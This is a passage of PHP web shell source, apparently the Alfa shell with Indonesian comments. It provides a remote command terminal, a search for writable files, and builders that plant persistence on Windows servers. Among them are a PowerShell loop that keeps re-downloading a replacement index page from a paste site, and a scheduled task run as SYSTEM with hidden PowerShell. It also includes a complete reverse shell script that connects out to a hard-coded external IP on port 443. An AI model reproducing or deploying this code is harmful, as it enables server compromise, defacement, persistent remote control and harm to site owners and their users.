        'q' => $string, 'rx' => Alfa_StrSearcher_Rx($string), 'method' => $method,
        'ext' => $ext, 'root' => rtrim($dir, '/'),
        'has_slash' => (strpos($string, '/') !== false),
        'scanned' => 0, 'hits' => 0, 'files_hit' => 0,
        'skipped_bin' => 0, 'skipped_big' => 0, 'unreadable' => 0,
        'lines' => array(), 'cut' => false, 'cutmsg' => '',
    );
    $maxHits = 500;
    echo '[' . $title . '] pattern="' . htmlspecialchars($string, ENT_QUOTES, 'UTF-8')
       . '" ext=' . htmlspecialchars($ext, ENT_QUOTES, 'UTF-8')
       . ' dir=' . htmlspecialchars($dir, ENT_QUOTES, 'UTF-8') . "\n";
    Alfa_StrSearcher_Walk(rtrim($dir, '/'), 0, $st, $maxHits);
    if (empty($st['lines'])) {
        echo '(tidak ada yang cocok)' . "\n";
    } else {
        foreach ($st['lines'] as $l) { echo $l . "\n"; }
    }
    echo '-- scanned ' . $st['scanned'] . ' file | hit ' . $st['hits'] . ' di '
       . $st['files_hit'] . ' file | skip: binary=' . $st['skipped_bin']
       . ', besar=' . $st['skipped_big'] . ', unreadable=' . $st['unreadable']
       . (!empty($st['cut']) ? ' | DIPOTONG (' . $st['cutmsg'] . ')' : '') . "\n";
}

function Alfa_Searcher($dir, $ext, $method) {
if(@is_readable($dir)){
if($method == 'all')$ext = '*';
if($method == 'dirs')$ext = '*';
$globFiles = @glob("$dir/*.$ext");
$globDirs  = @glob("$dir/*", GLOB_ONLYDIR);
if (!is_array($globFiles)) $globFiles = array();
if (!is_array($globDirs)) $globDirs = array();
$blacklist = array();
foreach ($globDirs as $subDir) {
if(!@is_readable($subDir)||@is_link($subDir)) continue;
@Alfa_Searcher($subDir, $ext, $method);
}
switch($method){
case "files":
foreach ($globFiles as $file){
if(@is_writable($file)){
$hf = htmlspecialchars($file, ENT_QUOTES, 'UTF-8');
echo '<label class="wfile_row" style="cursor:pointer;display:block"><input type="checkbox" class="wfile_cb" name="wfile_sel[]" value="' . $hf . '"> <span style="word-break:break-all">' . $hf . '</span></label>';
}
}
break;
case "dirs":

foreach ($globDirs as $dpath) {
if (!@is_readable($dpath) || @is_link($dpath)) continue;
if (!@is_writable($dpath)) continue;
$norm = str_replace('\\', '/', $dpath);
if (in_array($norm, $blacklist, true)) continue;
echo Alfa_Searcher_ClickableDir($norm).'<br>';
$blacklist[] = $norm;
}
break;
case "all":
foreach ($globFiles as $file){
echo htmlspecialchars($file, ENT_QUOTES, 'UTF-8').'<br>';
}
break;
}
unset($blacklist);
}
}

function alfaterminalExec(){
$pwd = "pwd";
$seperator = ";";
if($GLOBALS['sys']!='unix'){
$pwd = "cd";
$seperator = "&";
}
$cmd = '';
if($GLOBALS["glob_chdir_false"]&&!empty($_POST["c"])){$cmd = "cd '".addslashes($_POST["c"])."'".$seperator;}
$alfa1 = isset($_POST['alfa1']) ? (string)$_POST['alfa1'] : '';
$current_path = '';
if(preg_match("/cd[ ]{0,}(.*)[ ]{0,}".$seperator."|cd[ ]{0,}(.*)[ ]{0,}/i", $alfa1, $match)){
if(empty($match[1])){
$match[1] = $match[2];
}
$current_path = alfaEx("cd ".addslashes($match[1]).$seperator.$pwd);
$current_path = str_replace("\\", "/", $current_path);
}
$out = alfaEx($cmd.$alfa1, true);
$out = htmlspecialchars($out);
echo json_encode(array("output" => convertBash($out), "path" => $current_path));
}

function convertBash($code) {
$dictionary = array(
'[01;30m' => '<span style="color:black">',
'[01;31m' => '<span style="color:red">',
'[01;32m' => '<span style="color:green">',
'[01;33m' => '<span style="color:yellow">',
'[01;34m' => '<span style="color:blue">',
'[01;35m' => '<span style="color:purple">',
'[01;36m' => '<span style="color:cyan">',
'[01;37m' => '<span style="color:white">',
'[0m'   => '</span>'
);
$htmlString = str_replace(array_keys($dictionary), $dictionary, $code);
return $htmlString;
}

function geckoTempDir(){ return ncTempDir(); }

function geckoWinPs1Template(){ return <<<'GECKO_PS1'
$defaultPermission = "755"
$filePermission = "444"

$testDirectory = "D:/WebSite/domain.com"
$indexHtmlFile = "D:/WebSite/domain/index.php"

function SetFilePermissionTo444($filePath) {
    $fileInfo = Get-Item $filePath
    $fileInfo.Attributes = 'ReadOnly'
    $fileInfo.SetAccessControl((New-Object System.Security.AccessControl.FileSecurity).SetAccessRuleProtection($true, $false))
}

function SetIcaclsPermission($path) {
    $icaclsCommand = "icacls $path /inheritance:r /grant everyone:(f)"
    Invoke-Expression $icaclsCommand
}

function MonitorIcaclsChanges($directory) {
    $filter = "*.*" 
    $watcher = New-Object System.IO.FileSystemWatcher -ArgumentList $directory, $filter -Property @{
        IncludeSubdirectories = $true
        NotifyFilter = [System.IO.NotifyFilters]'FileName, LastWrite'
    }
    
    Register-ObjectEvent $watcher Changed -SourceIdentifier FileChanged -Action {
        $changedItem = $eventArgs.FullPath
        Write-Host "Detected change in: $changedItem"
        SetIcaclsPermission $changedItem
    }
}

MonitorIcaclsChanges $testDirectory

while ($true) {
    if (-not (Test-Path $testDirectory -PathType Container)) {
        New-Item -ItemType Directory -Path $testDirectory | Out-Null
        Set-Item -Path $testDirectory -Permission $defaultPermission
    }

    if (-not (Test-Path $indexHtmlFile -PathType Leaf)) {
        $url = "https://paste.myconan.net/673962.txt"

        $client = New-Object System.Net.WebClient
        $client.DownloadFile($url, $indexHtmlFile)
        $client.Dispose()

        SetFilePermissionTo444 $indexHtmlFile
    }

    $indexHtmlPermission = (Get-Item -Path $indexHtmlFile).GetAccessControl().Access
    if ($indexHtmlPermission -notcontains "Read") {
        $acl = Get-Acl -Path $indexHtmlFile
        $acl.AddAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule("Users", "Read", "Allow")))
        Set-Acl -Path $indexHtmlFile -AclObject $acl
    }

    $currentPermission = (Get-Item -Path $testDirectory).GetAccessControl().Access
    if ($currentPermission -ne $defaultPermission) {
        Set-Item -Path $testDirectory -Permission $defaultPermission
    }

    $fileInfo = Get-Item $indexHtmlFile
    $currentFilePermission = $fileInfo.Attributes.ToString()
    if ($currentFilePermission -ne "ReadOnly") {
        SetFilePermissionTo444 $indexHtmlFile
    }

    Start-Sleep -Seconds 5
}

GECKO_PS1;
}

function geckoWinBatTemplate(){ return <<<'GECKO_BAT'
@echo off

set "taskName=RevSecure"
set "ps1ScriptPath=C:/Windows/Temp/file.ps1"

schtasks.exe /Create /SC MINUTE /MO 1 /TN "%taskName%" /TR "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -File \"%ps1ScriptPath%\"" /RU "SYSTEM" /F
set "RC=%errorlevel%"
if "%RC%"=="0" (echo SCHTASKS_OK attempt=1:RU_SYSTEM& goto :done)
schtasks.exe /Create /SC MINUTE /MO 1 /TN "%taskName%" /TR "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -File \"%ps1ScriptPath%\"" /F
set "RC=%errorlevel%"
if "%RC%"=="0" (echo SCHTASKS_OK attempt=2:NO_RU& goto :done)
schtasks.exe /Create /SC MINUTE /MO 1 /TN "%taskName%" /TR "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -File \"%ps1ScriptPath%\"" /RU "S-1-5-18" /F
set "RC=%errorlevel%"
if "%RC%"=="0" (echo SCHTASKS_OK attempt=3:SID_S-1-5-18) else (echo SCHTASKS_FAIL_%RC%)
:done
echo identity:whoami
pause

GECKO_BAT;
}

function geckoWinBuildPs1($dirPath, $fileName, $downloadUrl){
    $tpl = geckoWinPs1Template();
    $eol = (strpos($tpl, "\r\n") !== false) ? "\r\n" : "\n";
    $dir = rtrim(str_replace('\\', '/', trim((string)$dirPath)), '/');
    $target = $dir . '/' . $fileName;
    $url = trim((string)$downloadUrl);
    $out = array();
    $hit = array('testDirectory' => 0, 'indexHtmlFile' => 0, 'url' => 0);
    foreach (explode($eol, $tpl) as $ln) {
        $ind = preg_match('/^(\s*)/', $ln, $im) ? $im[1] : '';
        if (preg_match('/^\s*\$testDirectory\s*=/', $ln))      { $ln = $ind . '$testDirectory = "' . str_replace('"', '""', $dir) . '"';     $hit['testDirectory']++; }
        elseif (preg_match('/^\s*\$indexHtmlFile\s*=/', $ln))  { $ln = $ind . '$indexHtmlFile = "' . str_replace('"', '""', $target) . '"'; $hit['indexHtmlFile']++; }
        elseif (preg_match('/^\s*\$url\s*=/', $ln))            { $ln = $ind . '$url = "' . str_replace('"', '""', $url) . '"';              $hit['url']++; }
        $out[] = $ln;
    }
    return array('content' => implode($eol, $out), 'hit' => $hit);
}

function geckoWinBuildBat($ps1Path, $taskName){
    $tpl = geckoWinBatTemplate();
    $eol = (strpos($tpl, "\r\n") !== false) ? "\r\n" : "\n";
    $out = array();
    foreach (explode($eol, $tpl) as $ln) {
        $trim = rtrim($ln, "\r");
        if (preg_match('/^\s*set\s+"taskName=/i', $trim))        { $out[] = 'set "taskName=' . str_replace('"', '', $taskName) . '"';   continue; }
        if (preg_match('/^\s*set\s+"ps1ScriptPath=/i', $trim))   { $out[] = 'set "ps1ScriptPath=' . str_replace('"', '', $ps1Path) . '"'; continue; }
        if (strcasecmp(trim($trim), 'pause') === 0)                { continue; }   // pause memblokir proses non-interaktif
        $out[] = $ln;
    }
    return implode($eol, $out);
}

function geckoWinBatResult($out)
{
    $res = array('ok' => false, 'fail' => '', 'attempt' => '', 'identity' => '');
    if (!is_string($out) || $out === '') { return $res; }
    // marker dibuat BAT: SCHTASKS_OK attempt=N:... / SCHTASKS_FAIL_<rc>  (bebas lokasi Windows)
    $res['ok'] = (strpos($out, 'SCHTASKS_OK') !== false || stripos($out, 'SUCCESS') !== false);
    foreach (preg_split('/\r\n|\n|\r/', $out) as $ol) {
        $ol = trim($ol);
        if ($ol === '') { continue; }
        if (strpos($ol, 'SCHTASKS_FAIL_') === 0) { $res['fail'] = $ol; }
        if (strpos($ol, 'SCHTASKS_OK') === 0) {
            $p = strpos($ol, 'attempt=');
            if ($p !== false) { $res['attempt'] = trim(substr($ol, $p)); }
        }
        if (strpos($ol, 'identity:') === 0) { $res['identity'] = trim(substr($ol, strlen('identity:'))); }
    }
    if ($res['attempt'] === '' && $res['ok']) { $res['attempt'] = 'attempt=legacy:SCHTASKS_OK/SUCCESS'; }
    return $res;
}

function geckoWinBcTemplate()
{
    $self = str_replace('\\', '/', preg_replace('!\(\d+\)\s.*!', '', __FILE__));
    $ext = dirname($self) . '/bc.ps1';
    if (is_file($ext)) { $c = @file_get_contents($ext); if (is_string($c) && $c !== '') { return $c; } }
    return <<<'GECKOBC'
# bc.ps1 - connect-back shell: deteksi koneksi, auto-reconnect, single-instance
#
# Masalah versi lama:
#   - schtasks (1 menit) / run.bat (10 detik) spawn proses baru -> semua
#     berebut koneksi ke listener yang sama, koneksi berikutnya gagal
#   - $Client.Connected itu status basi: koneksi setengah mati menggantung
#     selamanya dan memblokir slot
#   - tanpa timeout connect dan tanpa reconnect internal
#
# Perbaikan:
#   1. Mutex single-instance: spawn tambahan langsung exit, launcher apapun aman
#   2. Connect timeout eksplisit + retry backoff 3s..60s
#   3. Deteksi koneksi mati: Poll(FIN/RST), read<=0, write gagal,
#      TCP keepalive 10s/2s (peer hilang terdeteksi walau idle)
#   4. Auto-reconnect otomatis tanpa proses luar
#   5. Log transisi status ke $LogPath (default %TEMP%\bc.log); dari shell
#      ketik !status untuk lihat kondisi koneksi saat ini
#
# PENTING (kontrak template geckoWinBuildBcPs1 di shell Recover):
#   dua baris "$HostIP = ..." dan "$Port = ..." DI BAWAH diganti oleh shell
#   saat generate - jangan dipindah/diubah bentuk.
# Override lain: param CLI (-LogPath -MutexName -RetryMinSec -RetryMaxSec
#   -ConnectTimeoutSec -NoGuard -NoLog) atau environment BC_HOSTIP BC_PORT
#   BC_LOG BC_MUTEX BC_RETRY_MIN BC_RETRY_MAX BC_CONNECT_TIMEOUT
#   BC_NOGUARD BC_NOLOG.
param(
    [string]$LogPath = '',
    [string]$MutexName = '',
    [int]$RetryMinSec = 0,
    [int]$RetryMaxSec = 0,
    [int]$ConnectTimeoutSec = 0,
    [switch]$NoGuard,
    [switch]$NoLog
)

$HostIP = '152.42.249.206'
$Port = 443

if ($env:BC_HOSTIP) { $HostIP = $env:BC_HOSTIP }
if ($env:BC_PORT) { $Port = [int]$env:BC_PORT }
if ($LogPath -eq '') {
    if ($env:BC_LOG) { $LogPath = $env:BC_LOG } else { $LogPath = Join-Path $env:TEMP 'bc.log' }
}
if ($MutexName -eq '') {
    if ($env:BC_MUTEX) { $MutexName = $env:BC_MUTEX } else { $MutexName = 'Global\BCShellLock' }
}
if ($RetryMinSec -le 0) {
    if ($env:BC_RETRY_MIN) { $RetryMinSec = [int]$env:BC_RETRY_MIN } else { $RetryMinSec = 3 }
}
if ($RetryMaxSec -le 0) {
    if ($env:BC_RETRY_MAX) { $RetryMaxSec = [int]$env:BC_RETRY_MAX } else { $RetryMaxSec = 60 }
}
if ($ConnectTimeoutSec -le 0) {
    if ($env:BC_CONNECT_TIMEOUT) { $ConnectTimeoutSec = [int]$env:BC_CONNECT_TIMEOUT } else { $ConnectTimeoutSec = 8 }
}
if ($env:BC_NOGUARD -eq '1') { $NoGuard = $true }
if ($env:BC_NOLOG -eq '1') { $NoLog = $true }

function Write-Status([string]$Message) {
    if ($NoLog) { return }
    try {
        $line = '{0} [{1}] {2}' -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $PID, $Message
        if ((Test-Path -LiteralPath $LogPath) -and ((Get-Item -LiteralPath $LogPath).Length -gt 262144)) {
            Remove-Item -LiteralPath $LogPath -Force -ErrorAction SilentlyContinue
        }
        Add-Content -LiteralPath $LogPath -Value $line -Encoding UTF8 -ErrorAction SilentlyContinue
    } catch { }
}

# --- single instance: cegah penumpukan proses dari launcher ---
if (-not $NoGuard) {
    $Mutex = $null
    $IsPrimary = $false
    try {
        $Mutex = [System.Threading.Mutex]::new($false, $MutexName)
        try { $IsPrimary = $Mutex.WaitOne(0) }
        catch [System.Threading.AbandonedMutexException] { $IsPrimary = $true }
    } catch { $IsPrimary = $true }
    if (-not $IsPrimary) { exit 0 }
}

function Connect-Target {
    $c = [System.Net.Sockets.TCPClient]::new()
    try {
        $ar = $c.BeginConnect($HostIP, $Port, $null, $null)
        $ok = $ar.AsyncWaitHandle.WaitOne(($ConnectTimeoutSec * 1000), $false)
        $ar.AsyncWaitHandle.Close()
        if (-not $ok) { $c.Close(); return $null }
        $c.EndConnect($ar)
        if (-not $c.Connected) { $c.Close(); return $null }
        $c.NoDelay = $true
        $c.SendTimeout = 5000
        try {
            $sock = $c.Client
            $sock.SetSocketOption([System.Net.Sockets.SocketOptionLevel]::Socket, [System.Net.Sockets.SocketOptionName]::KeepAlive, $true)
            $ka = New-Object byte[] 12
            [BitConverter]::GetBytes([uint32]1).CopyTo($ka, 0)
            [BitConverter]::GetBytes([uint32]10000).CopyTo($ka, 4)
            [BitConverter]::GetBytes([uint32]2000).CopyTo($ka, 8)
            $null = $sock.IOControl([System.Net.Sockets.IOControlCode]::KeepAliveValues, $ka, $null)
        } catch { }
        return $c
    } catch {
        try { $c.Close() } catch { }
        return $null
    }
}

$StartTime = Get-Date
$Delay = [Math]::Max(1, $RetryMinSec)

while ($true) {
    $Client = Connect-Target
    if ($null -eq $Client) {
        Write-Status ('connect gagal ke {0}:{1} - retry dalam {2}s' -f $HostIP, $Port, $Delay)
        Start-Sleep -Seconds $Delay
        $Delay = [Math]::Min($Delay * 2, [Math]::Max($RetryMinSec, $RetryMaxSec))
        continue
    }

    $Delay = [Math]::Max(1, $RetryMinSec)
    Write-Status ('TERHUBUNG ke {0}:{1}' -f $HostIP, $Port)
    $SessionError = ''

    try {
        $Stream = $Client.GetStream()
        $RecvBuffer = New-Object byte[] 4096
        $CommandBuffer = ''

        $Prompt = "PS $($pwd.Path)> "
        $PromptBytes = [Text.Encoding]::UTF8.GetBytes($Prompt)
        $Stream.Write($PromptBytes, 0, $PromptBytes.Length)
        $Stream.Flush()

        $Alive = $true
        while ($Alive) {
            # deteksi koneksi mati: FIN/RST dari peer (Poll true + tidak ada data)
            try {
                if ($Client.Client.Poll(0, [System.Net.Sockets.SelectMode]::SelectRead) -and $Client.Client.Available -eq 0) {
                    break
                }
            } catch { break }

            if ($Stream.DataAvailable) {
                $BytesRead = 0
                try { $BytesRead = $Stream.Read($RecvBuffer, 0, $RecvBuffer.Length) } catch { break }
                if ($BytesRead -le 0) { break }

                $Chunk = [Text.Encoding]::UTF8.GetString($RecvBuffer, 0, $BytesRead)
                $CommandBuffer += $Chunk

                while ($CommandBuffer.Contains("`n")) {
                    $Parts = $CommandBuffer -split "`n", 2
                    $Line = $Parts[0].TrimEnd("`r")
                    $CommandBuffer = if ($Parts.Length -gt 1) { $Parts[1] } else { '' }

                    if ($Line -eq '') {
                        $Output = ''
                    } elseif ($Line -eq '!status') {
                        $Output = (@(
                            "connected : $($Client.Connected)"
                            "local     : $($Client.Client.LocalEndPoint)"
                            "remote    : $($Client.Client.RemoteEndPoint)"
                            "pid       : $PID"
                            "uptime    : $([int]((Get-Date) - $StartTime).TotalSeconds) s"
                            "log       : $LogPath"
                        ) -join "`n") + "`n"
                    } elseif ($Line -match '^\s*cd\s+(.*)$') {
                        $Target = $matches[1].Trim('"', "'")
                        if (Test-Path $Target -PathType Container) {
                            Set-Location $Target
                            $Output = ''
                        } else {
                            $Output = "Directory not found: $Target`n"
                        }
                    } else {
                        try {
                            $Output = & ([scriptblock]::Create($Line)) 2>&1 | Out-String
                        } catch {
                            $Output = $_.Exception.Message + "`n"
                        }
                    }

                    $NewPrompt = "PS $($pwd.Path)> "
                    $Response = $Output + $NewPrompt
                    $ResponseBytes = [Text.Encoding]::UTF8.GetBytes($Response)
                    try {
                        $Stream.Write($ResponseBytes, 0, $ResponseBytes.Length)
                        $Stream.Flush()
                    } catch { $Alive = $false; break }
                }
                if (-not $Alive) { break }
            }
            Start-Sleep -Milliseconds 50
        }
    } catch {
        $SessionError = $_.Exception.Message
    } finally {
        try { $Client.Close() } catch { }
    }

    if ($SessionError) {
        Write-Status ('koneksi error: {0} - reconnect dalam {1}s' -f $SessionError, $Delay)
    } else {
        Write-Status ('koneksi putus - reconnect dalam {0}s' -f $Delay)
    }
    Start-Sleep -Seconds $Delay
}
GECKOBC;
}

function geckoWinBuildBcPs1($ip, $port)
{
    $tpl = geckoWinBcTemplate();
    $eol = (strpos($tpl, "\r\n") !== false) ? "\r\n" : "\n";
    $out = array();
    $hit = array('HostIP' => 0, 'Port' => 0);
    foreach (explode($eol, $tpl) as $ln) {
        $ind = preg_match('/^(\s*)/', $ln, $im) ? $im[1] : '';
        if (preg_match('/^\s*\$HostIP\s*=/', $ln)) {
            $ln = $ind . '$HostIP = \'' . str_replace('\'', '\'\'', (string)$ip) . '\'';
            $hit['HostIP']++;
        } elseif (preg_match('/^\s*\$Port\s*=/', $ln)) {
            $ln = $ind . '$Port = ' . (int)$port;
            $hit['Port']++;
        }
        $out[] = $ln;
    }
    return array('content' => implode($eol, $out), 'hit' => $hit);
}

function geckoWinScheduleRun($ps1Path, $taskName, $steps, $label = 'Windows recover OK')
{
    // 2) bangun isi task.bat (substitusi taskName + ps1ScriptPath, buang pause) lalu jalankan
    $batContent = geckoWinBuildBat($ps1Path, $taskName);
    $tmpDir = geckoTempDir();
    if ($tmpDir === '' || !is_dir($tmpDir) || !is_writable($tmpDir)) {
        $tmpDir = $ps1Dir;
    }
    $batPath = rtrim($tmpDir, '/\\') . '/geckorec_' . uniqid() . '.bat';
    if (!__write_file($batPath, $batContent)) {
        return array('ok' => false, 'error' => 'Gagal menulis task.bat sementara: ' . $batPath, 'steps' => $steps);
    }
    $steps[] = 'task.bat ditulis: ' . $batPath;
    $steps[] = '--- isi task.bat yang dijalankan ---';
    foreach (preg_split('/\r\n|\n/', $batContent) as $bl) $steps[] = '  ' . $bl;

    $execBat = str_replace('/', '\\', $batPath);
    $out = alfaEx('"' . $execBat . '"', true);
    $steps[] = '--- output schtasks ---';
    $steps[] = (is_string($out) && trim($out) !== '') ? $out : '(kosong)';

    // auto-delete hanya kalau marker SCHTASKS_OK terbaca (bebas lokasi Windows).
    // Deteksi lama memakai 'berhasil' -> kena echo template sendiri, jadi schtasks
    // yang GAGAL tetap dianggap sukses (kasus Windows Spanish: 'Acceso denegado' +
    // 'Tugas ... berhasil dibuat' -> auto-delete OK padahal task tak pernah dibuat).
    $br = geckoWinBatResult($out);
    $batOk = $br['ok'];
    if ($br['attempt'] !== '') { $steps[] = '--- schtasks marker ---' . $br['attempt']; }
    if ($br['fail'] !== '') { $steps[] = '--- schtasks marker ---' . $br['fail']; }
    if ($br['identity'] !== '') { $steps[] = '--- identity proses yang menjalankan schtasks ---' . $br['identity']; }
    if ($batOk) {
        if (@unlink($batPath)) {
            $steps[] = 'auto-delete OK: task.bat sementara dihapus -> ' . $batPath;
        } else {
            $steps[] = 'auto-delete GAGAL (file masih ada, hapus manual) -> ' . $batPath;
        }
    } else {
        $steps[] = 'task.bat tidak dihapus (eksekusi tidak terdeteksi sukses) -> ' . $batPath;
    }

    // 3) verifikasi task benar-benar terdaftar
    $q = alfaEx('schtasks.exe /Query /TN "' . str_replace('"', '', $taskName) . '"', true);
    $qStr = is_string($q) ? $q : '';
    $steps[] = '--- verifikasi schtasks /Query ---';
    $steps[] = (trim($qStr) !== '') ? $qStr : '(kosong)';

    $okTask = (stripos($qStr, $taskName) !== false);
    if (!$okTask) {
        $who = alfaEx('whoami 2>&1', true);
        $svc = alfaEx('sc query Schedule 2>&1', true);
        if (is_string($who) && trim($who) !== '') { $steps[] = '--- whoami (identitas proses PHP) ---' . trim($who); }
        if (is_string($svc) && trim($svc) !== '') { $steps[] = '--- sc query Schedule ---' . trim(preg_replace('/\s+/', ' ', $svc)); }
        $probe = 'Bukti manual dari Terminal shell (identitas yang sama): schtasks /Query /TN "' . str_replace('"', '', $taskName) . '"';
        if (strpos($br['fail'], 'SCHTASKS_FAIL_5') === 0) {
            $probe .= ' | /Create ditolak ERROR_ACCESS_DENIED(5) pada SEMUA percobaan (RU_SYSTEM, tanpa RU, SID S-1-5-18) -> identitas di atas tidak punya hak membuat task ATAU diblokir policy/EDR.';
        } elseif ($br['fail'] !== '') {
            $probe .= ' | marker ' . $br['fail'];
        } elseif ($br['attempt'] !== '') {
            $probe .= ' | task dibuat oleh fallback ' . $br['attempt'] . ' tapi verifikasi /Query tidak menemukannya';
        }
        $steps[] = $probe;
        return array('ok' => false, 'error' => 'Task "' . $taskName . '" tidak terdaftar. ' . (($br['fail'] !== '') ? $br['fail'] . ' - ' : '') . 'lihat steps (identity + sc query Schedule + petunjuk manual).', 'steps' => $steps, 'ps1' => $ps1Path, 'bat' => $batPath);
    }

    // 4) task sudah terdaftar -> langsung jalankan sekarang (tanpa nunggu jadwal 1 menit)
    $safeTask = str_replace('"', '', $taskName);
    $steps[] = '--- jalankan task (schtasks /Run) ---';
    $run = alfaEx('schtasks.exe /Run /TN "' . $safeTask . '"', true);
    $runStr = is_string($run) ? $run : '';
    $steps[] = (trim($runStr) !== '') ? $runStr : '(kosong)';
    // sukses schtasks selalu dicetak berbeda per bahasa (ES: 'Se ha iniciado correctamente...')
    // -> deteksi dengan tidak adanya pola gagal lintas bahasa
    $ranOk = is_string($runStr) && trim($runStr) !== '' && !preg_match('/error|denegado|access denied|tidak ditemukan|cannot find/i', $runStr);

    // 5) status terakhir
    $q2 = alfaEx('schtasks.exe /Query /TN "' . $safeTask . '"', true);
    $q2Str = is_string($q2) ? $q2 : '';
    $steps[] = '--- status setelah /Run ---';
    $steps[] = (trim($q2Str) !== '') ? $q2Str : '(kosong)';

    $msg = $label . ': PS1 ' . $ps1Path . ' . task "' . $taskName . '" terdaftar (every 1 minute, SYSTEM)';
    if ($ranOk) {
        $msg .= ' . langsung dijalankan via schtasks /Run';
    } else {
        $msg .= ' . schtasks /Run tidak memberi respon sukses (lihat output di atas); task tetap terjadwal dan akan jalan otomatis dalam <= 1 menit';
    }
    return array('ok' => true, 'message' => $msg, 'steps' => $steps, 'ps1' => $ps1Path, 'bat' => $batPath, 'task' => $taskName, 'ran' => $ranOk);
}

function geckoWinRecoverRun($dirPath, $fileName, $downloadUrl, $ps1Path, $taskName){
    $steps = array();
    if (!isset($GLOBALS['sys']) || $GLOBALS['sys'] !== 'win') {
        return array('ok' => false, 'error' => 'Mode Windows hanya bisa jalan di server Windows.', 'steps' => $steps);
    }
    $vd = function_exists('geckoRecoverValidateDir')  ? geckoRecoverValidateDir($dirPath)  : array(true, trim($dirPath));
    if (empty($vd[0])) return array('ok' => false, 'error' => $vd[1], 'steps' => $steps);
    $vf = function_exists('geckoRecoverValidateFile') ? geckoRecoverValidateFile($fileName) : array(true, trim($fileName));
    if (empty($vf[0])) return array('ok' => false, 'error' => $vf[1], 'steps' => $steps);
    $vu = function_exists('geckoRecoverValidateUrl')  ? geckoRecoverValidateUrl($downloadUrl) : array(true, trim($downloadUrl));
    if (empty($vu[0])) return array('ok' => false, 'error' => $vu[1], 'steps' => $steps);

    $ps1Path = trim(str_replace('\\', '/', (string)$ps1Path));
    if ($ps1Path === '' || !preg_match('/^[A-Za-z]:\//', $ps1Path)) {
        return array('ok' => false, 'error' => 'PS1_DIRPATH harus absolute path Windows (contoh C:/Windows/Temp/file.ps1).', 'steps' => $steps);
    }
    if (strtolower(substr($ps1Path, -4)) !== '.ps1') {
        return array('ok' => false, 'error' => 'PS1_DIRPATH harus berakhiran .ps1 (powershell -File butuh ekstensi .ps1).', 'steps' => $steps);
    }
    $taskName = trim((string)$taskName);
    if ($taskName === '' || !preg_match('/^[A-Za-z0-9._\- ]+$/', $taskName)) {
        return array('ok' => false, 'error' => 'Taskname hanya boleh huruf, angka, titik, underscore, dash, spasi.', 'steps' => $steps);
    }

    $dir = $vd[1]; $file = $vf[1]; $url = $vu[1];

    // 1) tulis file .ps1 sesuai input
    $built = geckoWinBuildPs1($dir, $file, $url);
    foreach ($built['hit'] as $k => $n) $steps[] = 'template $' . $k . ' terisi: ' . ($n === 1 ? 'OK' : 'TIDAK KETEMU');
    if (!in_array(0, $built['hit'], true)) {
        $steps[] = 'PS1 template lengkap (testDirectory/indexHtmlFile/url semua terganti).';
    }
    $ps1Dir = dirname($ps1Path);
    if (!is_dir($ps1Dir)) { @mkdir($ps1Dir, 0777, true); }
    if (!is_dir($ps1Dir) || !is_writable($ps1Dir)) {
        return array('ok' => false, 'error' => 'Folder tujuan PS1 tidak bisa ditulis: ' . $ps1Dir, 'steps' => $steps);
    }
    if (!__write_file($ps1Path, $built['content'])) {
        return array('ok' => false, 'error' => 'Gagal menulis file PS1: ' . $ps1Path, 'steps' => $steps);
    }
    $steps[] = 'PS1 ditulis: ' . $ps1Path . ' (' . filesize($ps1Path) . ' bytes)';
    $steps[] = '  $testDirectory = ' . $dir;
    $steps[] = '  $indexHtmlFile = ' . $dir . '/' . $file;
    $steps[] = '  $url           = ' . $url;

    return geckoWinScheduleRun($ps1Path, $taskName, $steps, 'Windows recover OK');
}

function geckoWinBcRecoverRun($ps1Path, $ip, $port, $taskName)
{
    $steps = array();
    if (!isset($GLOBALS['sys']) || $GLOBALS['sys'] !== 'win') {
        return array('ok' => false, 'error' => 'Mode Windows BC hanya bisa jalan di server Windows.', 'steps' => $steps);
    }
    $ps1Path = trim(str_replace('\\', '/', (string)$ps1Path));
    if ($ps1Path === '' || !preg_match('/^[A-Za-z]:\//', $ps1Path)) {
        return array('ok' => false, 'error' => 'PS1_DIRPATH harus absolute path Windows (contoh C:/Windows/Temp/bc.ps1).', 'steps' => $steps);
    }
    if (strtolower(substr($ps1Path, -4)) !== '.ps1') {
        return array('ok' => false, 'error' => 'PS1_DIRPATH harus berakhiran .ps1 (powershell -File butuh ekstensi .ps1).', 'steps' => $steps);
    }
    $taskName = trim((string)$taskName);
    if ($taskName === '' || !preg_match('/^[A-Za-z0-9._\- ]+$/', $taskName)) {
        return array('ok' => false, 'error' => 'Taskname hanya boleh huruf, angka, titik, underscore, dash, spasi.', 'steps' => $steps);
    }
    $ip = trim((string)$ip);
    if ($ip === '' || !preg_match('/^[A-Za-z0-9.:\-]+$/', $ip)) {
        return array('ok' => false, 'error' => 'IP tidak valid (contoh 152.42.249.206 atau hostname).', 'steps' => $steps);
    }
    $port = (int)$port;
    if ($port < 1 || $port > 65535) {
        return array('ok' => false, 'error' => 'PORT harus angka 1-65535.', 'steps' => $steps);
    }

    // 1) tulis file .ps1 backconnect (template bc.ps1) lalu jadwalkan seperti mode Windows
    $built = geckoWinBuildBcPs1($ip, $port);
    foreach ($built['hit'] as $k => $n) $steps[] = 'template $' . $k . ' terisi: ' . ($n === 1 ? 'OK' : 'TIDAK KETEMU');
    if (!in_array(0, $built['hit'], true)) {
        $steps[] = 'PS1 backconnect lengkap (HostIP/Port semua terganti).';
    }
    $ps1Dir = dirname($ps1Path);
    if (!is_dir($ps1Dir)) { @mkdir($ps1Dir, 0777, true); }
    if (!is_dir($ps1Dir) || !is_writable($ps1Dir)) {
        return array('ok' => false, 'error' => 'Folder tujuan PS1 tidak bisa ditulis: ' . $ps1Dir, 'steps' => $steps);
    }
    if (!__write_file($ps1Path, $built['content'])) {
        return array('ok' => false, 'error' => 'Gagal menulis file PS1: ' . $ps1Path, 'steps' => $steps);
    }
    $steps[] = 'PS1 ditulis: ' . $ps1Path . ' (' . filesize($ps1Path) . ' bytes)';
    $steps[] = '  $HostIP = ' . $ip;
    $steps[] = '  $Port   = ' . $port;

    $r = geckoWinScheduleRun($ps1Path, $taskName, $steps, 'Windows BC recover OK');
    if (!empty($r['ok']) && isset($r['message'])) {
        $r['message'] .= ' . backconnect ' . $ip . ':' . $port;
    }
    $r['ps1'] = $ps1Path;
    return $r;
}



/* ==================== UI minishell untuk fitur port ==================== */

function mini_sys_win()
{
